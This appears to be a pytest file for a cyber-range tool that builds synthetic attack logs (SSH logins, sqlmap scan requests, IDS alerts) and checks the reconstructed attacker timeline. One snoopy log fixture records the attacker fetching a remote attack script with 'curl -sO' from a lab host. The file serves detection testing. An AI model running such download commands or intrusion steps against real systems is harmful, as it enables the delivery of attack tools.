"""The range's record of what it saw of an attacker, written from a run folder.

Each test builds a small run folder by hand: a manifest with range one's spec
and addresses, a few flows as the lab derives them from a capture, alerts of
several defenses, and lines of the logs that range one's sensors watch.
"""

import gzip
import importlib.util
import json
from pathlib import Path

import pytest

from bluefire_lab.range import seen
from bluefire_lab.range.spec import load

RANGE_ONE = Path(__file__).parents[1] / "range" / "range-one.yaml"
BOX_RECORDS = Path(__file__).parents[2] / "box" / "records.py"
ATTACKER, CLIENT, WEB = "172.18.0.1", "172.18.0.3", "172.18.0.4"
ADDRESSES = {
    "attacker": {"edge": ATTACKER},
    "inet": {"edge": "172.18.0.2"},
    "client": {"edge": CLIENT},
    "web": {"edge": WEB, "inside": "172.19.0.1", "mgmt": "172.20.0.2"},
    "db": {"inside": "172.19.0.2", "mgmt": "172.20.0.3"},
    "build": {"inside": "172.19.0.3", "mgmt": "172.20.0.4"},
    "manager": {"mgmt": "172.20.0.1"},
}
# The attacker's command ran from 18:40:00.250 to 18:50:00.500.
STARTED, ENDED = "2026-12-01T18:40:00.250000Z", "2026-12-01T18:50:00.500000Z"
ANSWERED, REFUSED = "1b", "14"


def flow(start: str, source: str, port: int, flags: str = ANSWERED, transport: str = "tcp", **raw) -> dict:
    """One flow of web's capture, in the shape of a line of events.network.ecs.ndjson.gz."""

    return {
        "@timestamp": f"2026-12-01T{start}Z",
        "event": {"start": f"2026-12-01T{start}Z", "end": f"2026-12-01T{start}Z"},
        "host": {"name": "web"},
        "source": {"ip": source, "port": 40000, "packets": 3},
        "destination": {"ip": WEB, "port": port},
        "network": {"transport": transport},
        "suricata": {"event_type": "flow", "tcp": {"tcp_flags_tc": flags}, **raw},
    }


def alert(when: str, host: str, level: object, **more) -> dict:
    document = {"@timestamp": f"2026-12-01T{when}Z", "host": {"name": host}, "labels": {}}
    if isinstance(level, int):
        document["event"] = {"severity": level}
    else:
        document["labels"]["level"] = level
    for key, value in more.items():
        document[key] = value
    return document


def a_run_folder(tmp_path: Path, path: dict | None = None) -> Path:
    folder = tmp_path / "run"
    folder.mkdir()
    text = RANGE_ONE.read_text(encoding="utf-8")
    handed = {"started": STARTED, "ended": ENDED, "exit_code": 0, "timed_out": False}
    manifest = {
        "range": "range-one",
        "spec": {"file": RANGE_ONE.name, "text": text},
        "containers": {host: {"addresses": found} for host, found in ADDRESSES.items()},
        "path": path if path is not None else {"steps": [], "outside": handed},
    }
    (folder / "manifest.json").write_text(json.dumps(manifest), encoding="utf-8")
    flows = [
        flow("18:39:59.000000", ATTACKER, 22),  # the engine's own probe, before the handoff
        flow("18:40:10.123456", ATTACKER, 80),
        flow("18:41:00.000100", ATTACKER, 22),
        flow("18:41:05.000000", ATTACKER, 8080, REFUSED),
        flow("18:41:06.000000", ATTACKER, 53, "0", "udp"),
        flow("18:42:00.000000", CLIENT, 80),  # a customer of the shop
        {**flow("18:42:01.000000", ATTACKER, 80), "suricata": {"event_type": "http"}},  # not a flow
        flow("18:51:00.000000", ATTACKER, 80),  # the engine's own probe, after it
    ]
    with gzip.open(folder / "events.network.ecs.ndjson.gz", "wt", encoding="utf-8") as out:
        out.write("".join(json.dumps(line) + "\n" for line in flows))
    alerts = {
        "alerts.ecs.ndjson": [
            alert(
                "18:30:00.000000", "web", 5, rule={"id": "5501", "description": "PAM: Login session opened."}
            ),
            alert(
                "18:40:12.500000",
                "web",
                6,
                rule={"id": "31106", "description": "A web attack returned code 200 (success)."},
                source={"ip": ATTACKER},
            ),
        ],
        "alerts.sigma.ecs.ndjson": [
            # A match on a web server's line has that line's time, to the whole second.
            alert(
                "18:40:00.000000",
                "web",
                "high",
                rule={"id": "x", "name": "SQL Injection Strings In URI"},
                source={"ip": ATTACKER},
                labels={"level": "high", "time_source": "log-second"},
            ),
            alert(
                "18:45:00.000000", "build", "low", rule={"id": "y", "name": "Linux Network Service Scanning"}
            ),
        ],
        "alerts.et-open.ecs.ndjson": [
            alert(
                "18:40:10.200000",
                "web",
                "medium",
                rule={"id": "1:2010094", "name": "ET SCAN Sqlmap SQL Injection Scan"},
                source={"ip": ATTACKER},
            )
        ],
        "alerts.aipt-sigma.ecs.ndjson": [],
        "alerts.someone-elses.ecs.ndjson": [
            alert("18:46:00.000000", "db", "critical", rule={"name": "A rule"})
        ],
    }
    for name, lines in alerts.items():
        (folder / name).write_text("".join(json.dumps(line) + "\n" for line in lines), encoding="utf-8")
    logs = folder / "raw" / "hosts" / "web" / "var" / "log"
    (logs / "nginx").mkdir(parents=True)
    (logs / "auth.log").write_text(
        f"2026-12-01T18:39:00.000000+00:00 web sshd[9]: Connection closed by {ATTACKER} port 39999\n"
        f"2026-12-01T18:40:20.111111+00:00 web sshd[10]: Accepted password for release-manager from {ATTACKER} "
        "port 40000 ssh2\n"
        f"2026-12-01T18:40:21.000000+00:00 web sshd[11]: Failed password for webadmin from {ATTACKER} port 40001 "
        "ssh2\n"
        f"2026-12-01T18:40:22.000000+00:00 web sshd[12]: Accepted publickey for ops from {CLIENT} port 40002 ssh2\n"
        f"2026-12-01T18:40:23.000000+00:00 web sshd[10]: Disconnected from user release-manager {ATTACKER} port "
        "40000\n"
        # Another address that only starts like the attacker's.
        f"2026-12-01T18:40:24.000000+00:00 web sshd[13]: Accepted password for staff1 from {ATTACKER}0 port 1 ssh2\n"
        f"no time here {ATTACKER}\n",
        encoding="utf-8",
    )
    (logs / "snoopy.log").write_text(
        f"2026-12-01T18:40:20.200000+00:00 web snoopy[20]: [login:release-manager ssh:({ATTACKER} 40000 {WEB} 22) "
        "sid:20 uid:1004 euid:1004 cwd:/tmp exe:/usr/bin/curl tag:(undefined)]: curl -sO "
        "http://inet/atomics/T1105/src/atomic.sh\n"
        "2026-12-01T18:40:20.300000+00:00 web snoopy[21]: [login:(unknown) ssh:((undefined)) sid:1 uid:33 euid:33 "
        "cwd:/ exe:/usr/bin/php tag:job:cache]: php /var/www/app/cron.php\n",
        encoding="utf-8",
    )
    (logs / "nginx" / "access.log").write_text(
        f'{ATTACKER} - - [01/Dec/2026:18:40:00 +0000] "GET /search.php?q=Blue%20mug HTTP/1.1" 200 273 "-" '
        '"sqlmap/1.8.4#stable (https://sqlmap.org)"\n'
        f'{CLIENT} - - [01/Dec/2026:18:40:01 +0000] "GET / HTTP/1.1" 200 100 "-" "curl/8.5.0"\n',
        encoding="utf-8",
    )
    return folder


def judged_by(rules: str) -> str:
    """The name that range one's spec gives the one defense that judges with these rules.

    An alert's line starts with it. The spec may rename a defense, and the record follows.
    """

    (name,) = [defense.name for defense in load(RANGE_ONE).defenses if rules in defense.rules]
    return name


def test_the_record_holds_what_the_range_saw_while_the_attacker_had_it_by_time(tmp_path: Path) -> None:
    lines, unread = seen.record(a_run_folder(tmp_path))

    assert lines == [
        {
            "time": "2026-12-01T18:40:00.000+00:00",
            "host": "web",
            "event": "alert",
            "text": f'{judged_by("sigma")}: alert "SQL Injection Strings In URI", level high, on what '
            f"came from {ATTACKER}",
        },
        {
            "time": "2026-12-01T18:40:00.000+00:00",
            "host": "web",
            "event": "request",
            "text": f"the web server answered 200 to GET /search.php?q=Blue%20mug from {ATTACKER} "
            "(sqlmap/1.8.4#stable (https://sqlmap.org))",
        },
        {
            "time": "2026-12-01T18:40:00.250+00:00",
            "host": "range-one",
            "event": "handed-over",
            "text": "the engine handed the sealed range to the outside attacker's command",
        },
        {
            "time": "2026-12-01T18:40:10.123+00:00",
            "host": "web",
            "event": "connection",
            "address": WEB,
            "port": 80,
            "from": ATTACKER,
            "from_port": 40000,
        },
        {
            "time": "2026-12-01T18:40:10.200+00:00",
            "host": "web",
            "event": "alert",
            "text": f'{judged_by("et-open")}: alert "ET SCAN Sqlmap SQL Injection Scan", level medium, on '
            f"what came from {ATTACKER}",
        },
        {
            "time": "2026-12-01T18:40:12.500+00:00",
            "host": "web",
            "event": "alert",
            "text": f'{judged_by("wazuh")}: alert "A web attack returned code 200 (success).", level 6, on '
            f"what came from {ATTACKER}",
        },
        {
            "time": "2026-12-01T18:40:20.111+00:00",
            "host": "web",
            "event": "login",
            "text": f"sshd accepted the password of release-manager from {ATTACKER}",
        },
        {
            "time": "2026-12-01T18:40:20.200+00:00",
            "host": "web",
            "event": "command",
            "text": f"release-manager, logged in over SSH from {ATTACKER}, started /usr/bin/curl in /tmp: curl -sO "
            "http://inet/atomics/T1105/src/atomic.sh",
        },
        {
            "time": "2026-12-01T18:40:21.000+00:00",
            "host": "web",
            "event": "login-refused",
            "text": f"sshd refused the password of webadmin from {ATTACKER}",
        },
        {
            "time": "2026-12-01T18:40:23.000+00:00",
            "host": "web",
            "event": "log",
            "text": f"auth.log: sshd[10]: Disconnected from user release-manager {ATTACKER} port 40000",
        },
        {
            "time": "2026-12-01T18:41:00.000+00:00",
            "host": "web",
            "event": "connection",
            "address": WEB,
            "port": 22,
            "from": ATTACKER,
            "from_port": 40000,
        },
        {
            "time": "2026-12-01T18:41:05.000+00:00",
            "host": "web",
            "event": "packets",
            "text": f"a TCP connection that was not accepted from {ATTACKER} to {WEB} port 8080",
        },
        {
            "time": "2026-12-01T18:41:06.000+00:00",
            "host": "web",
            "event": "packets",
            "text": f"3 udp packets from {ATTACKER} to {WEB} port 53",
        },
        {
            "time": "2026-12-01T18:45:00.000+00:00",
            "host": "build",
            "event": "alert",
            "text": f'{judged_by("sigma")}: alert "Linux Network Service Scanning", level low',
        },
        {
            "time": "2026-12-01T18:46:00.000+00:00",
            "host": "db",
            "event": "alert",
            "text": 'the rule set someone-elses: alert "A rule", level critical',
        },
        {
            "time": "2026-12-01T18:50:00.500+00:00",
            "host": "range-one",
            "event": "returned",
            "text": "the outside attacker's command ended: exit code 0",
        },
    ]
    # One line named the attacker host's address and had no time: it is counted, not dropped in silence.
    assert unread == 1


def test_a_run_whose_steps_the_engine_ran_is_covered_from_its_first_step_to_its_last(tmp_path: Path) -> None:
    steps = [
        {"id": "t01", "started": "2026-12-01T18:40:05.000000Z", "ended": "2026-12-01T18:40:15.000000Z"},
        {"id": "t02", "started": "2026-12-01T18:40:20.000000Z", "ended": "2026-12-01T18:40:20.150000Z"},
    ]

    lines, _ = seen.record(a_run_folder(tmp_path, {"steps": steps}))

    assert [line["time"][11:23] for line in lines] == [
        "18:40:10.123",
        "18:40:10.200",
        "18:40:12.500",
        "18:40:20.111",
    ]
    assert [line["event"] for line in lines] == ["connection", "alert", "alert", "login"]


def test_the_command_writes_the_file_beside_the_run_and_says_what_it_holds(
    tmp_path: Path, capsys: pytest.CaptureFixture
) -> None:
    folder = a_run_folder(tmp_path)

    code = seen.main(folder)

    written = [json.loads(line) for line in (folder / "seen.jsonl").read_text().splitlines()]
    assert code == 0
    assert written == seen.record(folder)[0]
    said = capsys.readouterr().out
    assert "16 lines: 2 connections, 5 alerts and 9 other lines" in said
    assert "1 log lines that name the attacker host's address had no time that could be read" in said


def test_a_run_without_the_captures_flows_is_refused_with_the_way_to_get_them(
    tmp_path: Path, capsys: pytest.CaptureFixture
) -> None:
    folder = a_run_folder(tmp_path)
    (folder / "events.network.ecs.ndjson.gz").unlink()

    assert seen.main(folder, tmp_path / "seen.jsonl") == 1
    assert not (tmp_path / "seen.jsonl").exists()
    assert "score the run with --suricata-image first" in capsys.readouterr().err


def test_the_boxes_own_reader_lists_the_record_and_pairs_its_connections_with_the_edge(
    tmp_path: Path,
) -> None:
    """The record is the third of the box's three records: box/records.py must read it as it is written."""

    if not BOX_RECORDS.is_file():
        pytest.skip("this checkout has no box/records.py")
    loaded = importlib.util.spec_from_file_location("box_records", BOX_RECORDS)
    records = importlib.util.module_from_spec(loaded)
    loaded.loader.exec_module(records)
    folder = a_run_folder(tmp_path)
    seen.main(folder)

    read = records.read(folder / "seen.jsonl")
    listed = records.listing([], [], read)
    # What crossed the box's port, as box/edge.py writes it: the same two connections, from the same port of
    # the box, each with its whole handshake a moment earlier.
    edge = [{"time": "2026-12-01T18:40:01.000+00:00", "event": "listening"}]
    for flow_number, (port, began, handshake) in enumerate(
        ((80, "18:40:10.120", "18:40:10.121"), (22, "18:40:59.990", "18:40:59.991")), 1
    ):
        edge.append(
            {
                "time": "2026-12-01T18:49:00.000+00:00",
                "event": "tcp-connection",
                "flow": flow_number,
                "connection": 1,
                "began": f"2026-12-01T{began}+00:00",
                "address": WEB,
                "port": port,
                "box_port": 40000,
                "syn": True,
                "syn_ack": True,
                "handshake": f"2026-12-01T{handshake}+00:00",
            }
        )
    agreed = records.agreement([], edge, read, ("10.253.0.1", 8787))

    assert len(read) == 16
    assert (
        listed[2]
        == "18:40:00.250  targets  range-one: the engine handed the sealed range to the outside attacker's command"
    )
    assert (
        listed[3]
        == f"18:40:10.123  targets  web accepted a connection from {ATTACKER} (its port 40000) on port 80"
    )
    assert agreed[1] == (
        "For connections opened in the ordinary way, not written by hand: the targets' own record holds 2 "
        "connections they accepted from the box, and the edge saw the box make 2 whole handshakes with them; "
        "paired one to one by address, port and the box's port, 2 agree",
        True,
    )
